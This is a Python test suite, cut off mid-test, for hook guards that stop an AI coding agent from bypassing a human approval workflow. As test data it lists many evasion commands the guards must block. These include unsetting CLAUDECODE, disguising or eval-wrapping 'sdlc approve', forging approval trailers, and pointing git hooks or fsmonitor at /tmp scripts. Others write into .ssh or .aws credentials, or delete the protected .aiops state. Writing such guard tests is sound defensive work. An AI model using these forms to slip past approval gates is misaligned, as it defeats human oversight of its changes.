"""Gate guards and hooks, driven through `bin/sdlc hook <event>` exactly as Claude Code calls them."""

import json
import os
import re
import unittest

from helpers import INTENT, PLAN, ROOT, SPEC, RepoCase, git

from sdlc_engine import artifacts as A


def guard_lookups(name):
    """The modules of the guards package whose definitions read NAME as a global, from the live sources (0028 R1-2):
    scripts/guards-names.py's `uses` (by scope, `symtable`) over each top-level statement of `guards/*.py`."""
    import ast
    import importlib.util

    spec = importlib.util.spec_from_file_location("guards_names", ROOT / "scripts" / "guards-names.py")
    names = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(names)
    out = []
    for f in sorted((ROOT / "lib" / "sdlc_engine" / "guards").glob("*.py")):
        src = f.read_text()
        for s in ast.parse(src).body:
            if names.bound(s) and name not in names.bound(s) and name in names.uses(ast.get_source_segment(src, s)):
                out.append(f.stem)
                break
    return out


def patch_guards(name, new=None, **kwargs):
    """Patch NAME in every module of the guards package that looks it up (0028 R-4): `guards` is a package, and each
    function reads its globals in its own module, so a patch on the facade wouldn't reach the code. The modules come
    from the live package (`guard_lookups`, R1-2). One object replaces NAME in all of them."""
    import contextlib
    import importlib
    from unittest import mock

    modules = guard_lookups(name)
    assert modules, f"no guards module looks up {name}"
    obj = mock.MagicMock(**kwargs) if new is None else new

    @contextlib.contextmanager
    def patched():  # applied on `with`, as mock.patch.object is
        with contextlib.ExitStack() as stack:
            for m in modules:
                stack.enter_context(mock.patch.object(importlib.import_module(f"sdlc_engine.guards.{m}"), name, obj))
            yield obj

    return patched()


ENGINE_SH_FORMS = (  # the plugin's hook wrapper run by the agent (0007 r8): every form is hook-only
    f'printf \'{{"prompt":"/zouj-ai-sdlc:setup solo"}}\' | {ROOT}/hooks/engine.sh prompt',
    "printf x | $CLAUDE_PLUGIN_ROOT/hooks/engine.sh prompt",
    'printf x | "${CLAUDE_PLUGIN_ROOT}/hooks/engine.sh" prompt',
    "printf x | ~/.claude/plugins/cache/m/zouj-ai-sdlc/0.2.0/hooks/engine.sh prompt",
    f"cd {ROOT}/hooks && ./engine.sh prompt < p.json",
    "cd $CLAUDE_PLUGIN_ROOT/hooks && ./engine.sh prompt < p.json",
    # a clone of the plugin in the repo (byte-equal to the plugin's file, see copy_plugin_engine)
    "hooks/engine.sh prompt < payload.json",
    "cd hooks && ./engine.sh prompt < p.json",
    "bash hooks/engine.sh prompt < p.json",
    "sh -x hooks/engine.sh prompt < p.json",
    "bash -c 'hooks/engine.sh prompt' < p.json",
    "source hooks/engine.sh",
    ". hooks/engine.sh",
    "env FOO=1 hooks/engine.sh prompt < p.json",
    # 0007 r10 MAJOR: cd/pushd options and forms the r9 path check read wrongly
    "cd -P ~/.claude/plugins/cache/m/zouj-ai-sdlc/0.2.0/hooks && ./engine.sh prompt < p.json",
    "cd -- $CLAUDE_PLUGIN_ROOT/hooks && ./engine.sh prompt < p.json",
    'cd -L "$CLAUDE_PLUGIN_ROOT"/hooks; ./engine.sh prompt',
    "pushd $CLAUDE_PLUGIN_ROOT/hooks && ./engine.sh prompt < p.json",
    f"pushd {ROOT}/hooks >/dev/null && ./engine.sh prompt < p.json",
    f"cd -P {ROOT}/hooks && ./engine.sh prompt < p.json",
    f"cd {ROOT} && cd hooks && ./engine.sh prompt < p.json",
    "cd scripts && popd && ./engine.sh prompt < p.json",
    "cd - && ./engine.sh prompt < p.json",
    "cd ~nosuchuser && ./engine.sh prompt < p.json",
    "cd /no/such/dir && ./engine.sh prompt < p.json",
    "bash -o posix hooks/engine.sh prompt < p.json",
    "hooks/engine.sh<p.json",
    # 0007 r11 MEDIUM: a glob or variable inside the name, other shells, and directory changes outside cd/pushd
    "bash $CLAUDE_PLUGIN_ROOT/hooks/engine.s? prompt < p.json",
    "bash ~/.claude/plugins/cache/m/zouj-ai-sdlc/0.2.0/hooks/engin?.sh prompt < p.json",
    "hooks/engine.s[h] prompt < p.json",
    "hooks/e*.sh prompt < p.json",
    "hooks/engine.{sh,x} prompt < p.json",
    "bash hooks/engine.sh$IFS'prompt' < p.json",
    "busybox sh hooks/engine.sh prompt < p.json",
    "fish hooks/engine.sh prompt < p.json",
    f"env -C {ROOT} ./engine.sh prompt < p.json",
    f"env --chdir={ROOT}/hooks ./engine.sh prompt < p.json",
    "CDPATH=/opt/plugin cd scripts && ./engine.sh prompt < p.json",
    "export CDPATH=/opt/plugin; cd scripts && ./engine.sh prompt < p.json",
    # 0007 r12 MAJOR: a variable or short glob as the name, or any name in the plugin's directory, before an event
    "N=engine.sh; bash $CLAUDE_PLUGIN_ROOT/hooks/$N prompt < p.json",
    "X=ngine.sh; bash hooks/e$X prompt < p.json",
    "bash $CLAUDE_PLUGIN_ROOT/hooks/e* prompt < p.json",
    "bash hooks/en* prompt < p.json",
    "f=$CLAUDE_PLUGIN_ROOT/hooks/engine.sh; bash $f prompt < p.json",
    "$f pre-bash < p.json",
    "bash ~/.claude/plugins/cache/m/zouj-ai-sdlc/0.2.0/hooks/run prompt < p.json",
    "hooks/e* session-start < p.json",
    # 0007 r13 MAJOR: a shell option with a separate argument, and a bare name a shell reads from the cwd
    "bash -O extglob $CLAUDE_PLUGIN_ROOT/hooks/engine.sh prompt < p.json",
    "bash +O extglob hooks/engine.sh prompt < p.json",
    "bash --rcfile /dev/null hooks/engine.sh prompt < p.json",
    "bash --init-file /dev/null ~/.claude/plugins/cache/m/zouj-ai-sdlc/0.2.0/hooks/engine.sh prompt < p.json",
    'bash -O extglob -c "$CLAUDE_PLUGIN_ROOT/hooks/engine.sh prompt" < p.json',
    "cd hooks && bash engine.sh prompt < p.json",
    "ln -s hooks/engine.sh run; bash run prompt < p.json",
    # 0007 r14: other shells
    "ash hooks/engine.sh prompt < p.json",
    "mksh hooks/engine.sh prompt < p.json",
    # 0007 r15: a glob or variable name at the script position, behind options or -c
    "bash -O extglob $CLAUDE_PLUGIN_ROOT/hooks/e* < p.json",
    'bash -c "$CLAUDE_PLUGIN_ROOT/hooks/e*" < p.json',
    "bash ~/.claude/plugins/cache/m/zouj-ai-sdlc/0.2.0/hooks/$N < p.json",
)
SDLC_GLOB_FORMS = (  # 0007 r11: a glob in the sdlc command word, behind python's own options
    "python3 -I ~/.claude/plugins/cache/m/zouj-ai-sdlc/0.2.0/bin/sdl? hook prompt < p.json",
    "python3 -I -u bin/sdl? hook prompt < p.json",
)
PROJECT_ENGINE_SH = (  # 0007 r9 MAJOR: a project's own engine.sh is not the plugin's and stays allowed
    "./engine.sh build",
    "bash scripts/engine.sh",
    "cd scripts && ./engine.sh",
    "cd -P scripts && ./engine.sh",
    "pushd scripts && ./engine.sh build",
    "env FOO=1 ./engine.sh build",
    "time ls *.sh",
    "$EDITOR notes.md",
    "make prompt",
    "npm run prompt",
    "bash scripts/engine.sh prompt",
    "bash -O extglob scripts/engine.sh build",
    "bash --rcfile /dev/null -i",
    # 0007 r14 MAJOR: other plugins' scripts and directories are not ours
    "bash ~/.claude/plugins/cache/other/tool/scripts/build.sh",
    "bash /home/u/.claude/plugins/cache/other/tool/1.0/scripts/run.sh --fast",
    'bash -c "ls ~/.claude/plugins/cache"',
    'bash -c "grep -r foo ~/.claude/plugins/marketplaces"',
    "sh ~/.claude/plugins/marketplaces/other/install.sh",
    # 0007 r15 MAJOR: a glob under a variable or plugins directory, as a later argument, is not ours
    "bash ./lint.sh $SRC/*",
    'bash -c "ls $TMPDIR/*"',
    'zsh -c "ls $BUILD/*"',
    'sh -c "cat ${HOME}/.config/*"',
    'bash -c "du -sh ~/.claude/plugins/cache/*"',
    'bash -c "ls ~/.claude/plugins/cache/*/"',
    'git commit -m "x; ./engine.sh"',
    "cat hooks/engine.sh",
    "grep -n prompt hooks/engine.sh",
)

class EditGuard(RepoCase):
    def edit(self, rel, content=None, old=None, new=None):
        path = str(self.root / rel)
        payload = (
            self.hook_input("Write", file_path=path, content=content)
            if content is not None
            else self.hook_input("Edit", file_path=path, old_string=old, new_string=new)
        )
        return self.hook("pre-edit", payload)

    def assertBlocked(self, r, *needles):
        self.assertEqual(r.returncode, 2, r.stderr)
        for n in needles:
            self.assertIn(n, r.stderr)

    def test_code_is_read_only_until_plan_approved(self):
        self.assertBlocked(self.edit("src/app.py", "x = 2\n"), "G-LOCK-01", "Procedure:")
        self.write("intent", INTENT)
        self.approve("intent")
        self.write("spec", SPEC)
        self.approve("spec")
        self.write("plan", PLAN)
        self.assertBlocked(self.edit("src/app.py", "x = 2\n"), "state 3 PLAN", "Plan Approved 0001")
        self.approve("plan")
        self.assertEqual(self.edit("src/app.py", "x = 2\n").returncode, 0)

    def test_docs_and_outside_paths_stay_writable(self):
        self.assertEqual(self.edit("docs/notes.md", "n").returncode, 0)
        self.assertEqual(
            self.hook("pre-edit", self.hook_input("Write", file_path="/tmp/x.py", content="")).returncode, 0
        )

    def test_policy_files_not_exempt(self):
        self.write("intent", INTENT)  # state 1: read-only
        for rel in ("CLAUDE.md", "REVIEW.md", "skills/x/SKILL.md", "agents/x.md", "NOTES.md"):
            self.assertBlocked(self.edit(rel, "x"), "G-LOCK-01")
        for rel in ("README.md", "sub/README.md", "CHANGELOG.md", "CONTRIBUTING.md", "SECURITY.md", "docs/x.md"):
            self.assertEqual(self.edit(rel, "x").returncode, 0, rel)

    def test_agent_cannot_approve_by_editing(self):
        self.write("intent", INTENT)
        r = self.edit(".aiops/0001-csv-export/intent.md", old="status: Draft", new="status: Approved")
        self.assertBlocked(r, "G-GATE-05", "Intent Approved 0001")
        self.assertEqual(
            self.edit(".aiops/0001-csv-export/intent.md", old="Users cannot", new="Reps cannot").returncode, 0
        )

    def test_agent_cannot_touch_approval_stamp(self):
        self.write("intent", INTENT)
        self.approve("intent")
        text = (self.d / "intent.md").read_text()
        forged = A.set_fields(text, {"approved-by": "someone else"})
        self.assertBlocked(self.edit(".aiops/0001-csv-export/intent.md", forged), "approved-by")

    def test_artifacts_are_created_in_order_and_as_draft(self):
        self.assertBlocked(
            self.edit(".aiops/0001-csv-export/spec.md", SPEC.format(id="0001")), "needs an approved intent.md"
        )
        self.write("intent", INTENT)
        self.approve("intent")
        self.assertBlocked(
            self.edit(
                ".aiops/0001-csv-export/spec.md", SPEC.format(id="0001").replace("status: Draft", "status: Approved")
            ),
            "must start as `status: Draft`",
        )
        self.assertEqual(self.edit(".aiops/0001-csv-export/spec.md", SPEC.format(id="0001")).returncode, 0)

    def test_plan_and_review_also_wait_for_their_upstream_gate(self):
        self.write("intent", INTENT)
        self.approve("intent")
        self.write("spec", SPEC)
        self.assertBlocked(
            self.edit(".aiops/0001-csv-export/plan.md", PLAN.format(id="0001")), "needs an approved spec.md"
        )
        self.approve("spec")
        self.write("plan", PLAN)
        self.assertBlocked(
            self.edit(".aiops/0001-csv-export/review.md", "---\nid: 0001\n---\n"), "needs an approved plan.md"
        )

    def test_id_is_immutable(self):
        self.write("intent", INTENT)
        self.assertBlocked(self.edit(".aiops/0001-csv-export/intent.md", old="id: 0001", new="id: 0002"), "id")
        self.write("intent", INTENT)
        self.approve("intent")
        self.assertBlocked(self.edit(".aiops/0001-csv-export/spec.md", SPEC.format(id="0009")), "id")

    def test_guardrail_config_is_human_owned(self):
        self.assertBlocked(self.edit(".aiops/config/readonly-exempt", "src/*"), "human-owned")
        self.assertBlocked(self.edit(".aiops/state/test-lock", ""), "engine state")

    def test_uninitialized_repo_is_untouched(self):
        import shutil

        shutil.rmtree(self.root / ".aiops")
        self.assertEqual(self.edit("src/app.py", "x = 3\n").returncode, 0)


class BashGuard(RepoCase):
    def bash(self, command):
        return self.hook("pre-bash", self.hook_input("Bash", command=command))

    def blocked(self, command):
        r = self.bash(command)
        return r.returncode == 2

    def test_read_only_state_blocks_shell_writes_to_code(self):
        for cmd in (
            "echo 1 > src/app.py",
            "sed -i 's/1/2/' src/app.py",
            "tee src/new.py < /dev/null",
            "cp README.md src/x.py",
            "rm src/app.py",
            "npm install left-pad",
            "python3 -m pip install x",
            "git apply fix.patch",
            "git stash",
            "make format",
            "cd src && touch y.py",
        ):
            self.assertTrue(self.blocked(cmd), cmd)

    def test_read_only_state_allows_reading_and_running(self):
        for cmd in (
            "ls -la > /dev/null 2>&1",
            "grep -rn x src | head",
            "make test",
            "git status",
            "git log -3",
            "cat > /tmp/scratch.txt <<'EOF'\nx > src/app.py\nEOF",
            "echo hi >> docs/notes.md",
            "git switch -c feat/0001-csv-export",
            "sdlc status",
            "python3 -c 'print(1)'",
        ):
            self.assertFalse(self.blocked(cmd), cmd)

    def test_execution_state_unlocks_shell_writes(self):
        self.to_execution()
        self.assertFalse(self.blocked("echo 2 > src/app.py"))
        self.assertFalse(self.blocked("npm install left-pad"))

    def test_staging_code_is_blocked_while_locked(self):
        (self.root / "src" / "app.py").write_text("y\n")
        self.assertTrue(self.blocked("git add -A"))
        self.assertTrue(self.blocked("git add src/app.py"))
        self.assertFalse(self.blocked("git add .aiops/0001-csv-export/intent.md"))
        git(self.root, "add", "src/app.py")
        self.assertTrue(self.blocked("git commit -m wip"))

    def test_always_blocked_regardless_of_state(self):
        self.to_execution()
        for cmd in (
            "sdlc approve 0001 plan",
            "~/.claude/plugins/x/bin/sdlc hook prompt < f",
            "python3 -c 'import sdlc_engine.approvals'",
            "git commit -m x -m 'AIOps-Approval: plan 0001'",
            "sed -i 's/Draft/Approved/' .aiops/0001-csv-export/plan.md",
            "echo 0001 > .aiops/state/active",
        ):
            self.assertTrue(self.blocked(cmd), cmd)

    def test_heredoc_redirect_after_marker(self):
        for cmd in (
            "cat <<EOF > src/app.py\nx = 2\nEOF",
            "cat <<'EOF' >> src/app.py\nx\nEOF",
            "cat <<-EOF > src/x.py\n\tx\n\tEOF",
            "tee src/a.py <<EOF\nx\nEOF",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        for cmd in ("cat <<'EOF' > /tmp/scratch.txt\nx > src/app.py\nEOF", "grep -c x <<< 'a > src/b.py'"):
            self.assertFalse(self.blocked(cmd), cmd)
        self.to_execution()
        for cmd in (
            "cat <<'EOF' > .aiops/0001-csv-export/intent.md\nstatus: Approved\nEOF",
            "cat <<EOF > .aiops/state/active\n0001\nEOF",
            "cat <<EOF > .aiops/config.json\n{}\nEOF",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        self.assertFalse(self.blocked("cat <<EOF > src/app.py\nx = 2\nEOF"))

    def test_heredoc_marker_in_arithmetic_or_ansi_c(self):
        for cmd in (
            "echo $((1<<EOF))\necho 1 > src/app.py",
            "(( x = 1<<EOF ))\necho 1 > src/app.py",
            "echo $'a<<EOF'\necho 1 > src/app.py",
            "echo $'it\\'s <<EOF'\nrm src/app.py",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        self.to_execution()
        self.assertTrue(self.blocked("echo $((1<<EOF))\nrm -rf .aiops\nEOF"))
        for cmd in ("x=$((1<<2))\necho $x", "cat <<EOF > /tmp/x\n$((1<<2))\nEOF\necho ok"):
            self.assertFalse(self.blocked(cmd), cmd)

    def test_heredoc_marker_in_quotes_or_comment(self):
        for cmd in (
            "echo '<<EOF'\necho 1 > src/app.py",
            'echo "x <<EOF"\nrm src/app.py',
            "# <<EOF\nrm src/app.py",
            "echo hi # cat <<EOF\necho 1 > src/app.py",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        self.to_execution()
        self.assertTrue(self.blocked("echo '<<EOF'\nsed -i s/Draft/Approved/ .aiops/0001-csv-export/intent.md"))
        self.assertFalse(self.blocked("cat <<'EOF' > src/app.py\n# '<<X' not a marker\nEOF"))

    def test_more_write_forms_while_locked(self):
        for cmd in (
            "git commit src/app.py -m x",
            "git commit -m x -- src/app.py",
            "git -C src checkout app.py",
            "cp -t src README.md",
            "cp --target-directory=src README.md",
            "find src -delete",
            "find src -name x -exec rm {} +",
            "awk -i inplace '{print}' src/app.py",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        for cmd in (
            "find src -name '*.py'",
            "git -C src status",
            "awk '{print}' src/app.py",
            "git commit -m 'msg with src/app.py in it'",
        ):
            self.assertFalse(self.blocked(cmd), cmd)

    def test_minor_write_forms(self):
        for cmd in (
            "git --work-tree=src checkout app.py",
            "git --work-tree src checkout app.py",
            "curl -o src/x https://example.com",
            "curl --output src/x https://example.com",
            "curl -sSLo src/x https://example.com",
            "wget -O src/x https://example.com",
            "wget --output-document=src/x https://example.com",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        for cmd in ("curl -s https://example.com", "curl -o /tmp/x https://example.com", "wget -q -O - https://e.x"):
            self.assertFalse(self.blocked(cmd), cmd)

    def test_aiops_tree_is_protected(self):
        self.write("intent", INTENT)
        self.assertTrue(self.blocked("rm -r .aiops/0001-csv-export"))  # state 1
        self.to_execution()
        for cmd in (
            "rm -r .aiops",
            "mv .aiops x",
            "rm -r .aiops/0001-csv-export",
            "rmdir .aiops/state",
            "cp -r .aiops/0001-csv-export .aiops/0002-copy",
            "git rm -r .aiops",
            "git mv .aiops/0001-csv-export y",
            "cd .aiops && rm -r 0001-csv-export",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        for cmd in ("cat .aiops/0001-csv-export/plan.md", "ls .aiops", "git add .aiops/0001-csv-export/plan.md"):
            self.assertFalse(self.blocked(cmd), cmd)

    def test_aiops_tree_is_protected_from_globs_and_find(self):
        self.to_execution()
        (self.root / ".aiops" / "state" / "test-lock").write_text("x")
        (self.root / "evil.patch").write_text(
            "diff --git a/.aiops/0001-csv-export/plan.md b/.aiops/0001-csv-export/plan.md\n"
            "--- a/.aiops/0001-csv-export/plan.md\n+++ b/.aiops/0001-csv-export/plan.md\n"
        )
        (self.root / "ok.patch").write_text(
            "diff --git a/src/app.py b/src/app.py\n--- a/src/app.py\n+++ b/src/app.py\n"
        )
        (self.root / "build").mkdir()
        for cmd in (
            "rm -rf .ai*",
            "rm -rf $PWD/.aiops",
            'rm -rf "$(pwd)/.aiops"',
            "rm -rf ${PWD}/.aiops/state",
            "cd .aiops && rm -rf *",
            "find . -name test-lock -delete",
            "find .aiops -delete",
            "find . -path '*/.aiops/*' -exec rm {} +",
            "find . -delete",
            "tar -xf x.tar -C .aiops",
            "git apply evil.patch",
            "git am evil.patch",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        for cmd in (
            "find . -name '*.pyc' -delete",
            "rm -rf build/*",
            "tar -xf x.tar -C build",
            "git apply ok.patch",
            "ls .ai*",
            "find .aiops -name '*.md'",
        ):
            self.assertFalse(self.blocked(cmd), cmd)

    def test_aiops_integrity_remaining_forms(self):
        self.to_execution()
        (self.root / ".aiops" / "state" / "test-lock").write_text("x")
        (self.root / "tab.patch").write_text(
            "--- a/.aiops/0001-csv-export/plan.md\t2026-01-01 00:00:00\n"
            "+++ b/.aiops/0001-csv-export/plan.md\t2026-01-01 00:00:00\n"
        )
        (self.root / "p0.patch").write_text("--- .aiops/0001-csv-export/plan.md\n+++ .aiops/0001-csv-export/plan.md\n")
        (self.root / "rel.patch").write_text("--- a/plan.md\n+++ b/plan.md\n")
        (self.root / "ok.patch").write_text("--- a/src/app.py\n+++ b/src/app.py\n")
        (self.root / "build").mkdir()
        for cmd in (
            "git apply tab.patch",
            "git apply -p0 p0.patch",
            "patch -p0 < p0.patch",
            "patch -i tab.patch",
            "git apply --directory=.aiops/0001-csv-export rel.patch",
            "patch -d .aiops/0001-csv-export < rel.patch",
            "cat ok.patch | git apply",
            "git apply -",
            "git am < /dev/stdin",
            "cat ok.patch | patch -p1",
            "tar -C .aiops -xf x.tar",
            "tar --extract -f x.tar --directory=.aiops/state",
            "tar xf x.tar -C .aiops",
            "cd .aiops && tar -xf /tmp/x.tar",
            "unzip x.zip -d .aiops",
            "unzip -o x.zip -d .aiops/state",
            "find . -iname TEST-LOCK -delete",
            "find . -ipath '*/.AIOPS/*' -delete",
            "rm -rf {.aiops,x}",
            "rm -rf .aiops/{state,config}",
            "d=.aiops; rm -rf $d",
            "d=.aiops/state && rm -rf ${d}/test-lock",
            "export d=.aiops; mv $d /tmp/a",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        for cmd in (
            "git apply ok.patch",
            "patch -p1 < ok.patch",
            "git am --abort",
            "git apply --directory=src rel.patch",
            "tar -C build -xf x.tar",
            "tar -C .aiops -cf /tmp/a.tar .",
            "tar -tf x.tar",
            "unzip x.zip -d build",
            "find . -iname '*.PYC' -delete",
            "rm -rf {build,dist}",
            "d=build; rm -rf $d",
            "x=1; echo $x",
        ):
            self.assertFalse(self.blocked(cmd), cmd)

    def test_review_round3_minor_forms(self):
        self.to_execution()
        (self.root / "cq.patch").write_text(
            '--- "a/.aio\\160s/0001-csv-export/plan.md"\n+++ "b/.aio\\160s/0001-csv-export/plan.md"\n'
        )
        (self.root / "build").mkdir()
        for cmd in (
            "git checkout main -- .github/workflows/aiops-gates.yml",
            "git restore -s main .claude/settings.json",
            "tar -xf x.tar -C.aiops",
            "git apply cq.patch",
            "echo x >> /tmp/someone/.ssh/config",
            "cp key /tmp/someone/.aws/credentials",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        for cmd in (
            "git checkout HEAD~1 .github",
            "git config --path core.fsmonitor /tmp/x",
            "git config -z core.editor /tmp/x",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        for cmd in (
            "git checkout main -- src/app.py",
            "git restore src/app.py",
            "tar -xf x.tar -Cbuild",
            "echo x >> /tmp/notes.txt",
        ):
            self.assertFalse(self.blocked(cmd), cmd)

    def test_engine_cannot_be_disguised(self):
        self.to_execution()
        for cmd in (
            "env -u CLAUDECODE sdlc approve 0001 plan",
            "unset CLAUDECODE",
            "unset FOO CLAUDE_CODE_CHILD_SESSION",
            "CLAUDECODE= bin/sdlc approve 0001 plan",
            "export CLAUDE_CODE_CHILD_SESSION=0",
            "env -i PATH=/usr/bin make test",
            "sdl\\c approve 0001 plan",
            '"sdlc" approve 0001 plan',
            "s=sdlc; $s approve 0001 plan",
            "$(which sdlc) hook prompt < f",
            "`which sdlc` close 0001",
            "sdlc legacy-approvals --write",
            "python3 -c 'import sdlc_engine'",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        for cmd in (
            "sdlc status",
            "sdlc validate --all",
            "git log --grep approve",
            "cat lib/sdlc_engine/guards.py",
            "echo $HOME",
            "make test",
            "sdlc where",
        ):  # 0007: it only prints the terminal command
            self.assertFalse(self.blocked(cmd), cmd)

    def test_shell_writes_respect_protected_paths(self):
        self.to_execution()
        wf = self.root / ".github" / "workflows"
        wf.mkdir(parents=True)
        (wf / "aiops-gates.yml").write_text("run: sdlc validate --all --ci\n")
        for cmd in (
            "sed -i s/validate/status/ .github/workflows/aiops-gates.yml",
            "cp x .claude/settings.json",
            "echo {} > package-lock.json",
            "rm .github/workflows/deploy.yml",
            "echo X=1 > .env",
            "tee secrets/token < /dev/null",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        self.assertFalse(self.blocked("echo x > src/app.py"))

    def test_0030_gitlab_pipeline_protected(self):
        """0030 S5 (AC-8): the GitLab audit pipeline is a protected path, as aiops-gates.yml is."""
        self.to_execution()
        (self.root / ".gitlab").mkdir()
        (self.root / ".gitlab" / "aiops-gates.gitlab-ci.yml").write_text("audit: {}\n")
        for cmd in ("sed -i s/validate/status/ .gitlab/aiops-gates.gitlab-ci.yml",
                    "echo x > .gitlab/aiops-gates.gitlab-ci.yml", "rm .gitlab/aiops-gates.gitlab-ci.yml"):
            self.assertTrue(self.blocked(cmd), cmd)

    def test_signing_toolchain_is_guarded(self):
        from helpers import ROOT

        self.to_execution()
        engine = ROOT / "lib" / "sdlc_engine" / "approvals.py"  # the installed plugin's code
        for cmd in (
            "git config gpg.ssh.program /tmp/s",
            "git config --local user.signingkey /tmp/k.pub",
            "git config --global gpg.format openpgp",
            "git config core.hooksPath /tmp/h",
            "git config --replace-all gpg.ssh.allowedSignersFile x",
            "cp /tmp/h .git/hooks/post-commit",
            "echo x >> .git/config",
            f"sed -i s/G/U/ {engine}",
            f"cp /tmp/x {ROOT}/hooks/guard-bash.sh",
            "git config core.fsmonitor /tmp/x.sh",
            "git config core.attributesFile /tmp/a",
            "git config filter.x.clean /tmp/x.sh",
            "git config include.path /tmp/inc",
            "git config includeIf.gitdir:/x.path /tmp/inc",
            "git config set gpg.ssh.program /tmp/s",
            "git config --file .git/config user.name x",
            "git config -f .git/config core.hooksPath /tmp/h",
            "git config --type bool core.fsmonitor true",
            "git config -e",
            "git config edit",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        for cmd in (
            "git config user.name",
            "git config --get gpg.format",
            "git config --list",
            "cat .git/config",
            "git config user.email me@example.com",
            "git config get core.fsmonitor",
            "git config -f /tmp/x.cfg a.b c",
            "git config --type bool --get core.filemode",
        ):
            self.assertFalse(self.blocked(cmd), cmd)

    def test_engine_cannot_be_disguised_further(self):
        self.to_execution()
        for cmd in (
            'export -n CLAUDECODE CLAUDE_CODE_CHILD_SESSION; f(){ sdlc "$@"; }; f approve 0001 intent',
            "export -n CLAUDECODE",
            "declare +x CLAUDECODE",
            "typeset +x CLAUDE_CODE_CHILD_SESSION",
            "env - PATH=/usr/bin make test",
            'function g { sdlc "$@"; }; g approve 0001 plan',
            "alias s=sdlc",
            "sdlc $(echo approve) 0001 intent",
            "x=approve; sdlc $x 0001 intent",
            "sdlc ${X:-approve} 0001 intent",
            "${s}lc approve 0001 intent",
            "echo approve 0001 intent | xargs sdlc",
            "cp bin/sdlc /tmp/s",
            "cp -r lib/sdlc_engine /tmp/e",
            "cat bin/sdlc > /tmp/s",
            "git commit -m \"$(printf 'AIOps-%s: plan 0001' Approval)\"",
            "git commit -m 'AIOps-Appro''val: plan 0001'",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        for cmd in (
            "sdlc status 0001",
            "sdlc new my-thing",
            "cat bin/sdlc",
            "f(){ echo hi; }; f",
            "x=1; echo $x",
            "export PATH=$PATH:/opt/bin",
        ):
            self.assertFalse(self.blocked(cmd), cmd)

    def test_no_false_positives(self):
        self.to_execution()
        for cmd in (
            "echo $HOME close the door",
            '[ "$CLAUDECODE" = 1 ] && echo inside',
            "git commit -m 'Close: AIOps-x Approval flow'",
            "echo $(date) approve later",
            "test $CLAUDE_CODE_CHILD_SESSION = 1",
            "git log --grep AIOps-Approval",
        ):
            self.assertFalse(self.blocked(cmd), cmd)
        for cmd in (
            "s=sdlc; $s approve 0001 plan",
            "x=1 && ${s}lc close 0001",
            "sudo $s approve 0001 plan",
            "echo $($s approve 0001 plan)",
            "CLAUDECODE= make test",
            "git commit -m 'AIOps-Approval : x'",
            "git commit -m \"$(printf 'AIOps-%s: plan 0001' Approval)\"",
        ):
            self.assertTrue(self.blocked(cmd), cmd)

    def test_wrapped_engine_calls(self):
        self.to_execution()
        for cmd in (
            'eval "$s approve 0001 plan"',
            'bash -c "$s approve 0001 plan"',
            'sh -c "$(which sdlc) approve 0001 plan"',
            "nice $s approve 0001 plan",
            "nice -n 5 $s approve 0001 plan",
            "timeout 5 $s approve 0001 plan",
            "xargs -I{} $s approve 0001 plan",
            "! $s approve 0001 plan",
            "{ $s approve 0001 plan; }",
            "env -u FOO $s approve 0001 plan",
            'a=CLAUDE; eval "unset ${a}CODE ${a}_CODE_CHILD_SESSION"',
            "export -n ${a}CODE",
            "env -u ${a}CODE make test",
            'm=AIOps-Approval; git commit -m "$m: plan"',
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        for cmd in (
            "echo $HOME close the door",
            "nice make test",
            "timeout 5 make check",
            "export PATH=$PATH:/opt/bin",
            "unset FOO",
        ):
            self.assertFalse(self.blocked(cmd), cmd)

    def test_engine_call_forms_round4(self):
        self.to_execution()
        for cmd in (
            "unset CLAUDE{CODE,_CODE_CHILD_SESSION}",
            "unset CLAUDE*",
            "export -n CLAUDE{CODE,}",
            "env -u CLAUDE{CODE,} make test",
            "exec -c bash",
            "eval \"$(printf 'unset CLAUDE%s CLAUDE_%s_CHILD_SESSION' CODE CODE)\"",
            "s=sdlc; while $s approve 0001 plan; do break; done",
            "until $s approve 0001 plan; do :; done",
            "coproc $s approve 0001 plan",
            "case x in x) $s approve 0001 plan;; esac",
            "trap '$s approve 0001 plan' EXIT",
            "/bin/bash -c '$s approve 0001 plan'",
            "busybox sh -c '$s approve 0001 plan'",
            "script -qc '$s approve 0001 plan' /dev/null",
            "echo '$s approve 0001 plan' | bash",
            "source <(echo $s approve 0001 plan)",
            "x=approve; $s $x 0001 plan",
            'FOO="a b" $s approve 0001 plan',
            "bin/sdl? approve 0001 plan",
            "bin/sdl[c] approve 0001 plan",
            "bin/sdl{c,} approve 0001 plan",
            "python3 bin/sdl? approve 0001 plan",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        for cmd in (
            'git push -u origin "$(git branch --show-current)"',
            "git push -u origin $BRANCH",
            "sort -u $f",
            "docker run -u $(id -u) img",
            "ps -u $USER",
            "python3 -u script.py $ARG",
            "curl -u $USER:$TOKEN https://example.com",
            "declare -r X=$Y",
            "unset arr[$i]",
            "sh scripts/x.sh $X hook",
            'm=AIOps-x; echo "Approval"',
            "while true; do make test; break; done",
            'for f in *.py; do echo "$f"; done',
            "$EDITOR notes.md",
        ):
            self.assertFalse(self.blocked(cmd), cmd)

    def test_review_round5_forms(self):
        from helpers import ROOT

        self.to_execution()
        for cmd in (
            '$GIT commit -m "fix: close the file handle"',
            '"$VENV/bin/pytest" -k "hook or approve"',
            "$PYTHON -m pytest -k hook",
            "$PYTHON manage.py approve 12",
            "npx tsc && $NODE dist/cli.js close",
            "$(npm bin)/eslint --rule hook src",
            "git checkout -- .",
            "git restore .",
        ):
            self.assertFalse(self.blocked(cmd), cmd)
        # `timeout 30 $TEST_CMD close` has the exact shape of `timeout 5 $s approve`: blocked on purpose
        for cmd in (
            "timeout 30 $TEST_CMD close",
            "x=approve; $s $x 0001 plan",
